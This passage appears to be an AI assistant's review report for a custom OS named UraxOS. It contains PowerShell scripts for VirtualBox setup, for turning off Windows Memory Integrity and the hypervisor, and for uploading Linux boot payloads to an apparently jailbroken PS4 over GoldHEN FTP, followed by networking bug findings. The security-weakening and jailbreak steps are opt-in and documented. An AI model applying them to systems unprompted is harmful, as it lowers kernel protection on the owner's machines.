if ($script:VBM) { Write-Ok ("VirtualBox " + (& $script:VBM --version)) }
else { Write-Bad 'VirtualBox is not installed. Install it from https://www.virtualbox.org/wiki/Downloads (official signed installer), then run again.'; $problems++ }

$cs  = Get-CimInstance Win32_ComputerSystem
$cpu = Get-CimInstance Win32_Processor | Select-Object -First 1
$hvPresent = [bool]$cs.HypervisorPresent
if ($hvPresent) {
    # NOTE: while a hypervisor runs, Win32_Processor reports VT-x/SLAT as False - that is NOT the BIOS state.
    Write-Warn2 'Windows hypervisor (Hyper-V) is running. VirtualBox will use the slow NEM fallback. Run UraxOS-FixSpeed.ps1 to see why and fix it.'
} elseif ($cpu.VirtualizationFirmwareEnabled) {
    Write-Ok 'VT-x/AMD-V is enabled in firmware and no hypervisor is running (fast mode).'
} else {
    Write-Bad 'VT-x/AMD-V looks disabled in BIOS/UEFI. Turn on "Intel Virtualization Technology" / "SVM" in the BIOS.'; $problems++
}

try {
    $dg = Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard -ErrorAction Stop
    $running = @($dg.SecurityServicesRunning)
    $vbs = @('off','enabled, not running','running')[[int]$dg.VirtualizationBasedSecurityStatus]
    Write-Host "  VBS: $vbs; Memory Integrity (HVCI) running: $($running -contains 2); Credential Guard running: $($running -contains 1)"
} catch { Write-Warn2 'Could not read Device Guard state.' }
try {
    $hvci = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity' -ErrorAction Stop
    Write-Host "  Memory Integrity setting (registry): Enabled=$($hvci.Enabled) Locked=$($hvci.Locked)"
} catch {}
Write-Host '  (hypervisorlaunchtype needs admin to read; UraxOS-FixSpeed.ps1 shows it.)'

$disk = Join-Path $KitDir 'disk'
$vdi  = Join-Path $disk 'uraxos.vdi'
$zip  = Join-Path $KitDir $ZipName
$drive = Get-PSDrive -Name ((Split-Path $KitDir -Qualifier).TrimEnd(':'))
$freeGB = [math]::Round($drive.Free / 1GB, 1)
if (Test-Path $vdi) {
    Write-Ok ("Disk present: {0} ({1:N1} GB)" -f $vdi, ((Get-Item $vdi).Length / 1GB))
    if ($freeGB -lt 10) { Write-Warn2 "Only $freeGB GB free; the dynamic disk can grow to $DiskGB GB." } else { Write-Ok "$freeGB GB free" }
} elseif (Test-Path $zip) {
    $sz = (Get-Item $zip).Length
    if ($sz -ne $ZipSize) { Write-Bad "Zip is $sz bytes, expected $ZipSize (still downloading or a different build)."; $problems++ }
    else { Write-Ok 'Disk zip present and complete' }
    $needGB = [math]::Ceiling(($ZipSize * 4) / 1GB)   # extracted VMDK + VDI + margin, measured: VDI ~17.6 GB from a 5.6 GB zip
    if ($freeGB -lt $needGB) { Write-Bad "Need about $needGB GB free on $($drive.Name):, have $freeGB GB."; $problems++ } else { Write-Ok "$freeGB GB free (need ~$needGB GB)" }
} else { Write-Bad "Neither $vdi nor $zip found."; $problems++ }

$vm = $null
if ($script:VBM) { $vm = Get-VmInfo }
if ($vm) { Write-Host "  VM '$VmName' exists, state: $($vm.VMState)" } else { Write-Host "  VM '$VmName' not created yet." }

if ($CheckOnly) { Write-Host "`nCheck only - nothing changed. Log: $log"; Stop-Transcript | Out-Null; exit $problems }
if ($problems -gt 0) { Write-Host "`nFix the [FAIL] items above, then run again. Log: $log"; Stop-Transcript | Out-Null; Read-Host 'Press Enter'; exit 1 }

# ================= 2. DISK (zip -> vmdk -> vdi, atomic) =================
if (-not (Test-Path $vdi)) {
    Write-Step 'Preparing the disk'
    if ($ZipSha256) {
        Write-Host '  Checking SHA256 (takes a minute)...'
        if ((Get-FileHash $zip -Algorithm SHA256).Hash -ne $ZipSha256.ToUpper()) { throw 'Zip hash mismatch - download it again.' }
    }
    $unz = Join-Path $KitDir 'unz'
    if (Test-Path $unz) { Remove-Item $unz -Recurse -Force }   # our own temp folder from an earlier failed run
    New-Item -ItemType Directory $unz, $disk -Force | Out-Null
    try {
        # tar.exe (built into Windows 10 1803+) is much faster than PS 5.1 Expand-Archive on multi-GB zips.
        & "$env:SystemRoot\System32\tar.exe" -xf $zip -C $unz
        if ($LASTEXITCODE -ne 0) { throw 'Unzipping failed.' }
        $vmdk = @(Get-ChildItem $unz -Recurse -Filter *.vmdk)
        if ($vmdk.Count -ne 1) { throw "Expected exactly one .vmdk in the zip, found $($vmdk.Count)." }
        # Clone to a temp name; only rename when the clone fully succeeded (a half-written VDI is never reused).
        $tmp = Join-Path $disk 'uraxos.tmp.vdi'
        if (Test-Path $tmp) { & $script:VBM closemedium disk $tmp 2>$null | Out-Null; Remove-Item $tmp -Force }
        Write-Host '  Converting streamOptimized VMDK to VDI (a few minutes)...'
        Invoke-VBM clonemedium disk $vmdk[0].FullName $tmp --format VDI | Out-Null
        Invoke-VBM modifymedium disk $tmp --resize ($DiskGB * 1024) | Out-Null
        & $script:VBM closemedium disk $tmp 2>$null | Out-Null
        & $script:VBM closemedium disk $vmdk[0].FullName 2>$null | Out-Null
        Rename-Item $tmp 'uraxos.vdi'
        Write-Ok "Disk ready: $vdi (the guest must grow its partition to use the extra space)"
    } finally {
        if (Test-Path $unz) { Remove-Item $unz -Recurse -Force }
    }
}

# ================= 3. VM settings (from the host) =================
$hostMB  = [int]($cs.TotalPhysicalMemory / 1MB)
$memMB   = [int]([math]::Min(8192, [math]::Max(4096, [math]::Floor($hostMB / 4 / 1024) * 1024)))   # 25% of RAM, 4-8 GB
$cores   = [int]((Get-CimInstance Win32_Processor | Measure-Object NumberOfCores -Sum).Sum)
$cpus    = [int]([math]::Min(8, [math]::Max(2, [math]::Floor($cores / 2))))                        # half the physical cores, 2-8
$modify  = @('--firmware','efi','--memory',$memMB,'--cpus',$cpus,
             '--graphicscontroller','vmsvga','--vram','128','--accelerate-3d','on',
             '--usb-xhci','on','--mouse','usbtablet','--rtc-use-utc','on',
             '--audio-driver','default','--audio-enabled','on','--audio-out','on','--audio-in','off',  # mic off by default (privacy)
             '--clipboard-mode','bidirectional','--nic1','nat')

# Controllers: match VID+PID (VID 045E alone = every Microsoft keyboard/mouse/webcam!).
# IDs are the commonly published ones; confirm yours with:  VBoxManage list usbhost
$pads = @(
    @{n='DualShock 4 v1';   v='054C'; p='05C4'}, @{n='DualShock 4 v2'; v='054C'; p='09CC'},
    @{n='DualSense';        v='054C'; p='0CE6'}, @{n='DualSense Edge'; v='054C'; p='0DF2'},
    @{n='Xbox 360 wired';   v='045E'; p='028E'}, @{n='Xbox One';       v='045E'; p='02D1'},
    @{n='Xbox One (2015)';  v='045E'; p='02DD'}, @{n='Xbox One S';     v='045E'; p='02EA'},
    @{n='Xbox Series X|S';  v='045E'; p='0B12'}
)

function Set-VmConfig {
    Invoke-VBM modifyvm $VmName @modify | Out-Null
    $info = Get-VmInfo
    # NAT SSH forward 127.0.0.1:2222 -> 22 (localhost only, not exposed to the LAN)
    if (-not ($info.Keys | Where-Object { $_ -like 'Forwarding*' -and $info[$_] -like 'ssh,*' })) {
        Invoke-VBM modifyvm $VmName --nat-pf1 "ssh,tcp,127.0.0.1,$SshPort,,22" | Out-Null
    }
    # Replace our old broad filters with VID+PID filters (only ones whose names we created).
    $idx = @($info.Keys | Where-Object { $_ -match '^USBFilterName(\d+)$' } | ForEach-Object { [int]$Matches[1] } | Sort-Object -Descending)
    foreach ($i in $idx) {
        if ($info["USBFilterName$i"] -in @('Sony controllers','Xbox controllers','PS4 controller') -or $info["USBFilterName$i"] -like 'UraxOS pad:*') {
            Invoke-VBM usbfilter remove ($i - 1) --target $VmName | Out-Null      # machinereadable is 1-based, usbfilter is 0-based
        }
    }
    $k = 0
    foreach ($p in $pads) {
        Invoke-VBM usbfilter add $k --target $VmName --name "UraxOS pad: $($p.n)" --vendorid $p.v --productid $p.p --active yes | Out-Null
        $k++
    }
    if ($FixedResolution) { Invoke-VBM setextradata $VmName 'GUI/AutoresizeGuest' 'false' | Out-Null }  # same as View > Auto-resize Guest Display (Host+G)
}

if (-not $vm) {
    Write-Step "Creating VM '$VmName' ($memMB MB RAM, $cpus CPUs, 3D on, EFI, xHCI, SSH on localhost:$SshPort)"
    if (-not (Confirm-Action 'Create the VM now?')) { Stop-Transcript | Out-Null; exit 0 }
    $vmDir = Join-Path ([Environment]::GetFolderPath('UserProfile')) "VirtualBox VMs\$VmName"
    if (Test-Path (Join-Path $vmDir "$VmName.vbox")) {
        # Leftover from a failed run: re-register instead of failing on "already exists".
        Invoke-VBM registervm (Join-Path $vmDir "$VmName.vbox") | Out-Null
    } else {
        Invoke-VBM createvm --name $VmName --ostype Fedora_64 --register | Out-Null
    }
    try {
        Set-VmConfig
        if (-not ((Get-VmInfo).Keys -contains 'storagecontrollername0')) {
            Invoke-VBM storagectl $VmName --name SATA --add sata --controller IntelAhci --portcount 1 | Out-Null
        }
        Invoke-VBM storageattach $VmName --storagectl SATA --port 0 --device 0 --type hdd --medium $vdi | Out-Null
    } catch {
        Write-Bad $_.Exception.Message
        # Never leave a half-made VM that a later run would "just start".
        if (Confirm-Action "Unregister the half-created VM (the disk file $vdi is kept)?") {
            & $script:VBM unregistervm $VmName 2>$null | Out-Null     # no --delete: the VDI is never removed
        }
        Stop-Transcript | Out-Null; Read-Host 'Press Enter'; exit 1
    }
    $vm = Get-VmInfo
} elseif ($vm.VMState -in @('poweroff','aborted','saved')) {
    # Show what differs from the recommended settings and offer to fix.
    $diff = @()
    if ($vm.accelerate3d -ne 'on') { $diff += '3D acceleration off' }
    if ($vm.graphicscontroller -ne 'vmsvga') { $diff += "graphics = $($vm.graphicscontroller)" }
    if ($vm.firmware -ne 'EFI') { $diff += "firmware = $($vm.firmware)" }
    if ($vm.xhci -ne 'on') { $diff += 'USB 3 (xHCI) off' }
    if (-not ($vm.Keys | Where-Object { $_ -like 'Forwarding*' -and $vm[$_] -like 'ssh,*' })) { $diff += 'no SSH port forward' }
    if ($vm.Values -contains 'Xbox controllers') { $diff += 'USB filter matches ALL Microsoft devices' }
    if ($diff.Count -gt 0 -or $FixedResolution) {
        Write-Step 'VM settings differ from recommended:'; $diff | ForEach-Object { Write-Warn2 $_ }
        if ($vm.VMState -eq 'saved') { Write-Warn2 'VM is in a saved state; settings can only change after a full shutdown (or discarding the saved state).' }
        elseif (Confirm-Action 'Apply the recommended settings? (disk and data are not touched)') { Set-VmConfig }
    } else { Write-Ok 'VM settings look right.' }
}

# ================= 4. START =================
$vm = Get-VmInfo
if ($vm.VMState -eq 'running') { Write-Ok 'UraxOS is already running.' }
else {
    Write-Step 'Starting UraxOS'
    Invoke-VBM startvm $VmName --type gui | Out-Null
}
Write-Host "`nSSH:  ssh -p $SshPort <user>@127.0.0.1"
Write-Host 'USB controllers pass through; Bluetooth pads do not (pair them by USB cable, or pass a whole USB Bluetooth dongle).'
if ($hvPresent) { Write-Warn2 'Running in slow mode (Hyper-V on). See UraxOS-FixSpeed.ps1.' }
Write-Host "Log: $log"
Stop-Transcript | Out-Null
```

### 2) `UraxOS-FixSpeed.ps1` — explain the slowness, turn Memory Integrity and the hypervisor off or back on (UAC)
```powershell
<#
  UraxOS-FixSpeed.ps1 - why VirtualBox is slow on this PC, and an opt-in, reversible fix.
  WHY: Memory Integrity (HVCI) needs VBS, which needs the Windows hypervisor. With it running,
       VirtualBox cannot use VT-x directly and falls back to "NEM" (VBox.log: "Attempting fall back to NEM").
       Turning off only hypervisorlaunchtype is not enough while HVCI/VBS stays configured.
  FIX:  HVCI Enabled=0 + bcdedit hypervisorlaunchtype off, then reboot.
  COST: lower kernel protection; WSL2, Windows Sandbox, Hyper-V VMs and some anti-cheat/security tools
        that need VBS stop working until you revert.
  Usage: .\UraxOS-FixSpeed.ps1            (status only, no admin)
         .\UraxOS-FixSpeed.ps1 -Disable   (asks, then UAC; saves the previous state)
         .\UraxOS-FixSpeed.ps1 -Restore   (asks, then UAC; restores the saved state)
#>
[CmdletBinding(DefaultParameterSetName='Status')]
param([Parameter(ParameterSetName='Off')][switch]$Disable,
      [Parameter(ParameterSetName='On')] [switch]$Restore,
      [switch]$Elevated)
$ErrorActionPreference = 'Stop'
$hvciKey = 'HKLM:\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity'
$state   = Join-Path $env:LOCALAPPDATA 'UraxOS\speed-backup.json'
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

function Get-LaunchType {   # needs admin; cmd /c avoids PowerShell mangling {current}
    $o = cmd /c 'bcdedit /enum {current}' 2>&1
    $l = $o | Select-String 'hypervisorlaunchtype'
    if ($l) { return ($l.Line -split '\s+')[-1] } else { return 'Auto (not set)' }
}
function Show-Status {
    $cs = Get-CimInstance Win32_ComputerSystem
    $dg = Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard
    $h  = Get-ItemProperty $hvciKey -ErrorAction SilentlyContinue
    Write-Host "Hypervisor running now     : $($cs.HypervisorPresent)"
    Write-Host "Memory Integrity running   : $(@($dg.SecurityServicesRunning) -contains 2)"
    Write-Host "Credential Guard running   : $(@($dg.SecurityServicesRunning) -contains 1)"
    Write-Host "HVCI registry Enabled/Locked: $($h.Enabled) / $($h.Locked)"
    if ($isAdmin) { Write-Host "hypervisorlaunchtype       : $(Get-LaunchType)" } else { Write-Host 'hypervisorlaunchtype       : (needs admin)' }
    $pol = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard' -ErrorAction SilentlyContinue
    if ($pol) { Write-Host 'WARNING: Device Guard is set by policy (GPO/MDM); a local change may be reverted.' -ForegroundColor Yellow }
    $log = Join-Path ([Environment]::GetFolderPath('UserProfile')) 'VirtualBox VMs\UraxOS test\Logs\VBox.log'
    if (Test-Path $log) {
        if (Select-String -Path $log -Pattern 'fall back to NEM' -Quiet) { Write-Host 'Last VM run: SLOW mode (NEM over Hyper-V).' -ForegroundColor Yellow }
        else { Write-Host 'Last VM run: fast mode (VT-x).' -ForegroundColor Green }
    }
}

if (-not $Disable -and -not $Restore) { Show-Status; exit 0 }

# Re-launch elevated (one UAC prompt); never auto-elevate without the user's switch.
if (-not $isAdmin) {
    Show-Status
    $what = 'turn OFF Memory Integrity and the Windows hypervisor'
    if ($Restore) { $what = 'RESTORE Memory Integrity and the hypervisor' }
    if ((Read-Host "`nThis will $what and needs a reboot. Continue? [y/N]") -notmatch '^(y|yes)$') { exit 0 }
    $sw = '-Disable'; if ($Restore) { $sw = '-Restore' }
    Start-Process powershell.exe -Verb RunAs -Wait -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-File',"`"$PSCommandPath`"",$sw,'-Elevated')
    exit 0
}

if ($Disable) {
    # Save the current state first so -Restore puts back exactly what was there.
    $h = Get-ItemProperty $hvciKey -ErrorAction SilentlyContinue
    New-Item -ItemType Directory (Split-Path $state) -Force | Out-Null
    if (-not (Test-Path $state)) {   # keep the ORIGINAL backup if run twice
        @{ HvciEnabled = $h.Enabled; LaunchType = (Get-LaunchType); Date = (Get-Date).ToString('s') } | ConvertTo-Json | Set-Content $state -Encoding UTF8
    }
    if ($h.Locked -eq 1) { Write-Warning 'Memory Integrity is UEFI-locked; it cannot be turned off from Windows. Nothing changed.'; Read-Host 'Enter'; exit 1 }
    if (-not (Test-Path $hvciKey)) { New-Item $hvciKey -Force | Out-Null }
    Set-ItemProperty $hvciKey -Name Enabled -Value 0 -Type DWord
    cmd /c 'bcdedit /set {current} hypervisorlaunchtype off' | Out-Host
    Write-Host "Done. Backup: $state. Reboot, then run this script again: 'Hypervisor running now' should be False."
} else {
    $b = $null; if (Test-Path $state) { $b = Get-Content $state -Raw | ConvertFrom-Json }
    $en = 1; if ($b -and $b.HvciEnabled -ne $null) { $en = [int]$b.HvciEnabled }
    Set-ItemProperty $hvciKey -Name Enabled -Value $en -Type DWord
    if ($b -and $b.LaunchType -match '^(Off|off)$') { Write-Host 'hypervisorlaunchtype was already Off before; leaving it.' }
    else { cmd /c 'bcdedit /set {current} hypervisorlaunchtype auto' | Out-Host }
    Write-Host 'Restored. Reboot to apply. (Windows Security > Device security > Core isolation shows the result.)'
    if (Test-Path $state) { Remove-Item $state }
}
if ((Read-Host 'Reboot now? [y/N]') -match '^(y|yes)$') { Restart-Computer }
```
Manual revert without the script, from an admin prompt:
```
reg add HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity /v Enabled /t REG_DWORD /d 1 /f
bcdedit /set {current} hypervisorlaunchtype auto
```
Then reboot. The Memory Integrity toggle in Windows Security works too.

### 3) `UraxOS-PS4.ps1` — verify the boot files and send them over GoldHEN FTP (the README layout)
```powershell
<#
  UraxOS-PS4.ps1 - send ps4-multiboot files to the PS4 in the layout its README documents:
     /data/linux/boot/  bzImage, initramfs.cpio.gz, bootargs.txt
     /user/home/        ps4-mesa.tar.xz (+ any <name>-ps4-rootfs.tar.* found in -SourceDir)
     /data/payloads/    linux-2048mb*.bin  (FW 14.02 uses the -14.02 variants; other FW the plain ones)
  Transfer is ALWAYS binary (README: ASCII/Auto mode corrupts bzImage).
  ps4-multiboot does NOT boot kernels from a USB stick; -MesaToUsb only copies ps4-mesa.tar.xz to a
  stick (the README's documented way to move it into an installed distro).
  Usage: .\UraxOS-PS4.ps1 -Ps4Ip 192.168.1.50            (enable GoldHEN FTP first; port 2121)
         .\UraxOS-PS4.ps1 -MesaToUsb E:
#>
[CmdletBinding()]
param(
    [string]$SourceDir = (Join-Path $env:USERPROFILE 'Downloads\UraxOS-PS4'),
    [string]$Ps4Ip,
    [int]   $Port = 2121,
    [string]$Firmware = '13.52',        # owner's PS4; 13.52 is inside the README's 5.05-14.02 range but not in its tested list
    [string]$MesaToUsb
)
$ErrorActionPreference = 'Stop'

# ---- 1. verify every file against SHA256SUMS (release v1.5.0-beta.9) ----
$sums = Join-Path $SourceDir 'SHA256SUMS'
if (-not (Test-Path $sums)) { throw "SHA256SUMS not found in $SourceDir" }
foreach ($line in Get-Content $sums) {
    $hash, $name = $line -split '\s+', 2
    $f = Join-Path $SourceDir $name.TrimStart('*')
    if (-not (Test-Path $f)) { throw "Missing: $name" }
    if ((Get-FileHash $f -Algorithm SHA256).Hash -ne $hash.ToUpper()) { throw "Hash mismatch: $name - download it again." }
}
Write-Host 'All files match SHA256SUMS.' -ForegroundColor Green

# ---- optional: mesa to a USB stick ----
if ($MesaToUsb) {
    $dl  = $MesaToUsb.TrimEnd(':\')
    $vol = Get-Volume -DriveLetter $dl
    if ($vol.DriveType -ne 'Removable') { throw "$dl`: is not a removable drive; refusing." }
    if ($vol.FileSystem -notin @('FAT32','exFAT')) { Write-Warning "$dl`: is $($vol.FileSystem); FAT32 or exFAT is the safest choice for a Linux guest." }
    $dst = "$dl`:\ps4-mesa.tar.xz"
    if ((Test-Path $dst) -and ((Read-Host "$dst exists. Overwrite? [y/N]") -notmatch '^(y|yes)$')) { exit 0 }
    Copy-Item (Join-Path $SourceDir 'ps4-mesa.tar.xz') $dst -Force
    if ((Get-FileHash $dst).Hash -ne (Get-FileHash (Join-Path $SourceDir 'ps4-mesa.tar.xz')).Hash) { throw 'Copy verify failed.' }
    Write-Host "Copied and verified: $dst"
    if (-not $Ps4Ip) { exit 0 }
}
if (-not $Ps4Ip) { throw 'Give -Ps4Ip (shown in GoldHEN when its FTP server is on) or -MesaToUsb.' }

# ---- 2. plan ----
$payloads = @('linux-2048mb.bin','linux-2048mb-gaming.bin')
if ($Firmware -eq '14.02') { $payloads = @('linux-2048mb-14.02.bin','linux-2048mb-14.02-gaming.bin') }
$plan = @()
foreach ($n in 'bzImage','initramfs.cpio.gz','bootargs.txt') { $plan += @{ L = $n; R = "/data/linux/boot/$n" } }
$plan += @{ L = 'ps4-mesa.tar.xz'; R = '/user/home/ps4-mesa.tar.xz' }
Get-ChildItem $SourceDir -Filter '*-ps4-rootfs.tar.*' -ErrorAction SilentlyContinue | ForEach-Object { $plan += @{ L = $_.Name; R = "/user/home/$($_.Name)" } }
foreach ($n in $payloads) { $plan += @{ L = $n; R = "/data/payloads/$n" } }

# ---- 3. FTP helpers (binary, passive, anonymous - GoldHEN's FTP has no login) ----
function New-Ftp($path, $method) {
    $r = [Net.FtpWebRequest]::Create("ftp://$Ps4Ip`:$Port$path")
    $r.Method = $method; $r.UseBinary = $true; $r.UsePassive = $true; $r.KeepAlive = $false
    $r.Credentials = New-Object Net.NetworkCredential('anonymous','')
    $r.Timeout = 15000; $r.ReadWriteTimeout = 300000
    return $r
}
function Get-RemoteSize($path) {
    try { $resp = (New-Ftp $path ([Net.WebRequestMethods+Ftp]::GetFileSize)).GetResponse(); $s = $resp.ContentLength; $resp.Close(); return $s } catch { return -1 }
}
function New-RemoteDir($path) {
    $acc = ''
    foreach ($part in ($path.Trim('/') -split '/')) {
        $acc += "/$part"
        try { (New-Ftp $acc ([Net.WebRequestMethods+Ftp]::MakeDirectory)).GetResponse().Close() } catch {}   # exists = fine
    }
}
function Send-File($local, $remote) {
    $req = New-Ftp $remote ([Net.WebRequestMethods+Ftp]::UploadFile)
    $in = [IO.File]::OpenRead($local); $out = $req.GetRequestStream()
    try { $in.CopyTo($out, 1MB) } finally { $out.Close(); $in.Close() }
    $req.GetResponse().Close()
}

# ---- 4. confirm, upload, verify sizes ----
Write-Host "`nWill upload to ftp://$Ps4Ip`:$Port (binary mode):"
$overwrite = @()
foreach ($p in $plan) {
    $rs = Get-RemoteSize $p.R
    $tag = ''; if ($rs -ge 0) { $tag = ' (EXISTS - will be replaced)'; $overwrite += $p.R }
    Write-Host ("  {0,-34} -> {1}{2}" -f $p.L, $p.R, $tag)
}
$q = 'Upload now?'; if ($overwrite.Count) { $q = "Upload and REPLACE $($overwrite.Count) existing file(s)?" }
if ((Read-Host "$q [y/N]") -notmatch '^(y|yes)$') { exit 0 }

foreach ($p in $plan) {
    $lf = Join-Path $SourceDir $p.L
    New-RemoteDir (Split-Path $p.R -Parent).Replace('\','/')
    Write-Host "  sending $($p.L) ..."
    Send-File $lf $p.R
    $rs = Get-RemoteSize $p.R
    if ($rs -ne (Get-Item $lf).Length) { throw "Size check failed for $($p.R): PS4 has $rs bytes, PC has $((Get-Item $lf).Length)." }
}
Write-Host "`nDone. On the PS4: GoldHEN > Payloads > $($payloads[0]) (use the -gaming one on a PS4 Pro)." -ForegroundColor Green
Write-Host 'A black screen / "No signal" for 1-2 minutes is normal (README).'
```

### Notes for the owner
- In `UraxOS-Test.ps1` the controller IDs in `$pads` are the commonly published VID:PID pairs. I did not confirm them against devices on this PC (none was plugged in to check). Run `VBoxManage list usbhost` with the pad connected and adjust the list if needed.
- `GUI/AutoresizeGuest=false` stops the guest resolution from following the window size (same as View > Auto-resize Guest Display). It is opt-in through `-FixedResolution`.
- After turning off speed protection with `-Disable` and rebooting, look in a new `VBox.log`. The line "fall back to NEM" should be gone. The `Show-Status` in `UraxOS-FixSpeed.ps1` checks this automatically.
- No script deletes the VDI, the zip or a VM without a confirmation prompt. Unregistering after a failed create keeps the disk file.

### Files reviewed
- `C:\Users\odh23\Downloads\UraxOS-test\Start UraxOS test.cmd`
- `C:\Users\odh23\uraxos\os\vbox\Setup UraxOS.cmd`
- `C:\Users\odh23\uraxos\os\vbox\package\Create UraxOS VM.cmd`
- `C:\Users\odh23\Downloads\UraxOS-PS4\` (SHA256SUMS, bootargs.txt, kernel.info)
- `%USERPROFILE%\VirtualBox VMs\UraxOS test\Logs\VBox.log`
- `C:\Users\odh23\uraxos\docs\install-guide.md` has no VirtualBox or PS4 section.

---

## 5. Internet and networking

All VM checks were read-only. Nothing was switched on or off, edited or committed.

The VM has one wired network card: enp0s3, connected, IP 10.0.2.15, DNS from NetworkManager 192.168.1.1. It has no Wi-Fi hardware, so the Wi-Fi scan and connect code was only read, not run. Flathub responds slowly (summary.idx returned 200 after 13.5s). ghcr.io is reachable (401 on /v2/).

**HIGH**

1. **The bridge freezes the whole shell.**
   - What happens: in `os/shell/bridge.cpp:124-153`, `net()` waits on the synchronous `run()` (`waitForFinished`). That is up to 8s for `nmcli device` and then up to 12s for `device wifi list`.
   - Other blocking calls: `wifiConnect()` (lines 155-162) can block for 30s, and `setWifi()` (line 120) for 8s.
   - Why it freezes everything: the bridge runs on the main thread (QWebChannel). Every Wi-Fi scan or connect locks the shell, and the 400ms timer that calls `setWifi` (`host.js:160`) does too.
   - Fix: make these calls asynchronous like `svc()` (QProcess's finished signal, then send the reply), or move them into new `svc/netx` ops: `wifi-list`, `wifi-connect` and `wifi-radio`.

2. **"Check for updates" fails for every profile.**
   - What happens: `svc/settings:166` runs `urax-update check` without pkexec. As guest it returns `error: ... This command must be executed as the root user`, so the screen always shows "Could not check for updates" (`host.js:382`).
   - Related: `urax-update channel` crashes with a Python `JSONDecodeError` when not run as root, because `bootc status` needs root. `update-status` then quietly falls back to `URAX_DEFAULT_CHANNEL`, so a channel change never shows on screen.
   - Fix: run check and status from a root oneshot service (for example `urax-update-check.service`) that writes `/run/uraxos/update.json`. Any profile can start that service and read the file.
   - Alternative fix: compare `skopeo inspect docker://$URAX_IMAGE_REF:$chan` with the booted digest.
   - Also: make `current_ref` fail with a clear error, and cut the check timeout from 1800s (`settings:167`) to about 90s.

3. **Store search waits 150s, then fails.**
   - What happens: there is no appstream data (`/var/lib/flatpak/appstream/flathub/x86_64` does not exist). Searching for firefox returned after exactly 150s with `{"ok":false,"error":"Command '['flatpak', 'search', ...]' timed out after 150 seconds"}`. The screen shows "searching" the whole time and then pops up that raw Python text (`host-store.js:65`).
   - Why guests can't fix it: the polkit rule in `50-uraxos.rules:12-14` refuses every `org.freedesktop.Flatpak.*` action for profiles outside wheel, `appstream-update` and `metadata-update` included. Guests can never refresh the app catalog.
   - Fix:
     - Add a root timer and a boot oneshot that run `flatpak update --appstream --system`.
     - Let everyone run `appstream-update` and `metadata-update`.
     - Give the search about 20s. If the appstream folder is missing, return `{ok:false, error:'The app catalog is still downloading'}`.
     - Show plain-language errors in the UI.

**MEDIUM**

4. **`netx status` reads DNS and metered wrongly.**
   - What happens: `nm()` calls `stdout.strip()` (`netx:29`), which also removes the empty `ipv4.dns` line at the start. The raw output is `\n unknown \n no`, so every value moves up one line.
   - Result: DNS shows `"dns":"unknown"`, and metered is read from `ignore-auto-dns`. Metered therefore always shows off, and the switch flips back.
   - Fix: use `rstrip('\n')` (or no strip) for `-g` queries, or ask for each field separately.

5. **Airplane mode is detected wrongly on real hardware.**
   - What happens: `netx:56-57` checks `'enabled' not in nmcli radio all`. The VM prints `missing enabled missing enabled`. On a real Wi-Fi card, `WIFI-HW` says "enabled" even with the radios off, so airplane mode is never detected.
   - Fix: read `nmcli -t -f WIFI,WWAN radio`, and count it as airplane mode when neither field says "enabled".
   - Also: airplane mode doesn't turn Bluetooth off, even though the screen sets `bt=false` (`host.js:948`). Add `rfkill block bluetooth`, which uaccess allows.

6. **Changes report success without checking whether they worked.**
   - `dns` ignores both nmcli exit codes and always returns ok (`netx:116-122`). It also runs `connection up`, which can drop the connection for up to 30s.
   - `hotspot off` always returns ok (`netx:108-109`).
   - The UI ignores `r.ok` for airplane mode (`host.js:948`) and shows "Not connected" for any metered failure (`host.js:947`).
   - Fix: check the exit codes, return nmcli's stderr as `error`, and show it to the user. Use `nmcli device reapply <dev>` instead of `connection up`.

7. **`wifiConnect` can say "Connected" when it isn't.**
   - What happens: when `waitForFinished(30000)` times out or nmcli never starts, `exitCode()` is still 0, so the call returns "ok" (`bridge.cpp:160-161`). The destructor then kills nmcli in the middle of connecting.
   - The Wi-Fi password is passed as a command-line argument, so other profiles can see it with `ps`.
   - Fix:
     - Check both `waitForFinished` and `exitStatus`.
     - Pass the password on stdin with `nmcli --ask`, or through a temporary keyfile with 0600 permissions.
     - Show nmcli's reason, such as a wrong password. `host.js:186` and `host-greeter.js:99` currently drop it.

**LOW**

8. **Data usage is only counted while the interface is running.**
   - `host.js:922` updates it every 5 minutes, separately for each network interface, virtual ones included (veth, virbr, waydroid).
   - After a reboot where the new counter is at or above the old `last_rx`, the traffic from just before the reboot is counted wrongly (`netx:84-85`).
   - Fix: count with a user systemd timer, take only interfaces under `/sys/class/net/*/device`, and store `boot_id` to detect reboots.

9. **The proxy setting only reaches KDE apps.**
   - It is written only to `kioslaverc` (`netx:130-141`), so Flatpak apps, curl and Chromium don't see it.
   - Fix: also write `environment.d/90-proxy.conf` (`http(s)_proxy`), and tell the user to sign out and back in.

10. **Some Wi-Fi network names break the parser, and "Scan again" doesn't really rescan.**
    - Splitting nmcli's terse output on ":" breaks names that contain ":" (nmcli writes them as `\:`) (`bridge.cpp:139-141`). Fix: split only on colons that aren't escaped.
    - "Scan again" never forces a new scan. Fix: add `--rescan yes`.

**Not checked**

- NetworkManager permissions couldn't be tested properly. Under runuser, with no active session, `network-control` and `modify.system` show `auth`, and `enable-disable` shows `no`. In a real active session, Fedora's defaults should allow them, and no UraxOS rule blocks DNS or the hotspot for non-admins. This still needs a check from inside the guest's own session.
- `svc store installed` returned `[]` because the VM has no Flatpak apps installed.

---

## 6. Designer (PC + Console)

**How it was checked:**
- The design page was loaded locally with the real host-*.js layers and a stand-in for `urax.svc`, in each mode: window, desktop/bar, greeter and console. Computed styles were measured. Sizes are CSS pixels at 1920x1080.
- Nothing was edited, committed, rebooted or controlled.

**Limits:**
- The live VM screenshot came back all black, so the taskbar and desktop come from today's earlier VM capture.
- KDE apps were not rendered live; the KDE findings come from the config files.
- Not checked this round: Text Editor, Photos (its empty state is in screenshot 04), the PC Mode flyouts, and the Win+V/W/X/R/H panels.

### Top issues, by visual impact

1. **The notification badge covers the clock (real VM).**
